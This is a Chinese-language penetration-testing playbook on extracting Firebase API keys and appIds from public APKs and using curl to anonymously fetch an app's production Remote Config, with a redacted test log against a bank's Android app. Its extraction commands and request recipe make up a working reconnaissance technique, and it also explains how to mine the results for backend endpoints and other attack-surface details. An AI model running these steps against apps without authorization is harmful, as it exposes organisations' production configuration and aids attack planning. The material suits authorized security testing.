# Firebase Remote Config REST 匿名拉取（APK 提 key/appId）

## 0. 一句话
Firebase Remote Config 的 `firebase:fetch` 只认 **API key + appId**，不认安装态。从公开 APK 里抠出这两样，
就能在任意机器上把该 App 的**生产 Remote Config 全量配置**拉下来：后端 API 拓扑、强制升级阈值、功能开关、第三方项目 ID。

## 1. 前置条件
- 目标有公开发布的 Android/iOS App，且使用 Firebase Remote Config。
- 能拿到该 App 的 APK/IPA（应用商店镜像、官网分发、APKPure 等）。
- 项目**未启用 App Check 强制校验**，且 API key 未做「仅限 Android 包名+签名」限制（默认状态下通常如此）。
- 无需账号、无需安装 App、无需真实 `app_instance_id`。

## 2. 从 APK 提取三要素

需要的三样东西：

| 要素 | 形式 | 用途 |
|---|---|---|
| API key | `AIza[0-9A-Za-z_-]{35}` | `X-Goog-Api-Key` 头 |
| appId | `1:<PROJECT_NUMBER>:android:<HASH>` | body 的 `app_id` |
| PROJECT_ID | 如 `xxx-android-da61c` | URL 路径里的项目名 |

```bash
# Flutter (Dart AOT)：libapp.so 里的 Dart 字符串常常是明文
unzip -l app.apk | grep -E 'lib/.*/libapp\.so'
unzip -o app.apk 'lib/arm64-v8a/libapp.so' -d apk_x/
file apk_x/lib/arm64-v8a/libapp.so           # ELF = 未加固；几十 KB 的 blob = 已加固/加密

strings -a apk_x/lib/arm64-v8a/libapp.so | grep -E '^AIza[0-9A-Za-z_-]{35}$' | sort -u
strings -a apk_x/lib/arm64-v8a/libapp.so | grep -E '^1:[0-9]+:(android|ios):[0-9a-f]+$' | sort -u
strings -a apk_x/lib/arm64-v8a/libapp.so | grep -iE 'firebase|firebaseremoteconfig' | head

# 原生/React Native：扫 dex 与资源
unzip -o app.apk 'classes*.dex' 'resources.arsc' -d apk_x/
strings -a apk_x/classes*.dex | grep -E '^AIza[0-9A-Za-z_-]{35}$' | sort -u
strings -a apk_x/resources.arsc | grep -iE 'google_app_id|firebase|projects/' | head

# 也可以用 apktool 反编译后 grep（smali 里常能看到 appId 常量与项目名）
# apktool d app.apk -o apk_smali && grep -rE 'AIza[0-9A-Za-z_-]{35}|[0-9]+:android:[0-9a-f]+' apk_smali | head
```

> 同一 APK 里经常有多把 key（不同 SDK / 环境）。全部抠出来逐一试，命中率更高。

## 3. 发请求（核心）

```bash
PROJECT_ID='<PROJECT_ID>'          # 如 xxx-android-xxxxx
API_KEY='<FIREBASE_API_KEY>'       # AIza...
APP_ID='<PROJECT_NUMBER>:android:<HASH>'

curl -sS --noproxy '*' -X POST \
  "https://firebaseremoteconfig.googleapis.com/v1/projects/${PROJECT_ID}/namespaces/firebase:fetch" \
  -H "X-Goog-Api-Key: ${API_KEY}" \
  -H 'Content-Type: application/json' \
  -d "{
        \"app_instance_id\":\"c0ffee00-1111-2222-3333-444455556666\",
        \"app_id\":\"${APP_ID}\",
        \"language_code\":\"es-AR\",
        \"platform_version\":\"33\",
        \"time_zone\":\"America/Argentina/Buenos_Aires\",
        \"app_version\":\"1.6.4\",
        \"app_build\":\"10604\",
        \"package_name\":\"com.<pkg>\"
      }" \
  -o rc.json -w 'HTTP %{http_code}  %{size_download} bytes\n'
```

要点：
- `app_instance_id` **随便一个 UUIDv4** 即可，不需要真实设备/安装态。
- `language_code` / `time_zone` / `platform_version` 尽量贴合目标地区与真实机型，影响按条件分发的条目。
- `app_version` / `app_build` / `package_name` 用 APK 里的真实值，可避免按版本分桶导致的部分条目缺失。

## 4. 判据

```bash
jq '.entries | length' rc.json          # 条目数；>0 即成立
jq -r '.entries[].key' rc.json          # 列出所有配置键
jq -r '.entries[] | select(.value|test("https?://")) | .key + " = " + .value' rc.json
```

| 现象 | 结论 |
|---|---|
| 200 + `entries` 非空 | **成立**：配置可匿名拉取 |
| 200 + `entries` 为 `[]` | 项目存在但无配置，或 appId/条件不匹配；换个 app_version 再试 |
| 403 `PERMISSION_DENIED` / `API key not valid` | key 被限制（包名/签名/IP）、key 不属于该项目、或项目已强制 App Check |
| 403（换 appId 就 403） | appId 与 PROJECT_ID 不匹配——正常，说明返回是真实校验结果 |
| 400 `INVALID_ARGUMENT` | body 缺 `app_id`/格式错 |

## 5. 返回体里挖什么（真正的情报）

- **后端 API 拓扑**：`*_url` / `*_base_url` / `endpoint` / `baseUrl` 类键，常见形如
  `https://api.<domain>/<path>/mobile-<biz>/v1.0/`。一次拿全移动端各业务线基址，直接进攻击面枚举。
- **版本与发布策略**：`min_version_app_*`、`force_update`、`latest_version` —— 得到强制升级阈值，
  可反推哪些旧版本还放行、加固/风控是哪个版本引入的。
- **功能/渠道开关**：`on_off_*`、`enable_*`、`feature_*` —— 判断未上线/隐藏/区域限定的入口是否存在。
- **第三方 ID**：问卷（Qualtrics）、分析、客服、支付 SDK 的项目/调查 ID —— 横向资产测绘线索。
- **运营文案 key**：暴露未发布活动名与业务规划。

## 6. 失败排查顺序
1. 403 → 换 APK 内第二把/第三把 key；确认 `package_name`+`app_version`+`app_build` 与 APK 完全一致。
2. 仍 403 → 试 `app_instance_id` 用 UUIDv4（别用固定串）、`platform_version` 用该 App 支持的最低/最高版本。
3. 仍 403 → 项目可能启用 App Check，需要 Play Integrity/DeviceCheck token，成本高，一般放弃。
4. URL 里 PROJECT_ID 猜错 → 一定要从 `resources.arsc` / `google-services.json` / smali 里取准确值，
   不要用包名猜；PROJECT_ID 与 appId 里的 PROJECT_NUMBER 不是一回事。
5. 本机有代理 → 统一加 `--noproxy '*'`，避免中间代理伪造 200。

## 7. 注意事项
- **只读**。不要调用 `updateMask` / PATCH / 写接口，那会改生产 App 的行为。
- Firebase API key 本身是半公开标识（随 APK 分发），不要把它当「泄露凭据」上报；本条的价值在
  **配置内容**（拓扑/阈值/开关），不在 key 是否可见。
- 该接口对任意 App 用户都开放，所以定性是「配置面未做访问收敛」，severity 通常 medium，
  除非配置里直接有密钥/内部系统地址。

## 8. 实测记录（去标识化）
- 目标：某银行 Android App（Flutter，versionCode 10604）的同名 Firebase 项目。
- 请求：上述 curl（任意 UUID、真实 package/version），无账号、无安装、无 App Check 令牌。
- 回显：`HTTP 200`，`15146` 字节，`entries` 共 `26` 条。
- 关键键：`url_data_prod`（含 4 条生产 base URL：`mobile-individuos/v1.0`、`mobi-core/v2.0`、
  `mobi-home/v2.0`、`mobi-core-privado/v2.0`）、`min_version_app_android=1.09.55`、
  `on_off_app_android=OFF`、若干运营文案与第三方问卷项目 ID。
- 对照：同 APK 第二把 key → 200 同配置；换一个不属于该项目的 appId → 403。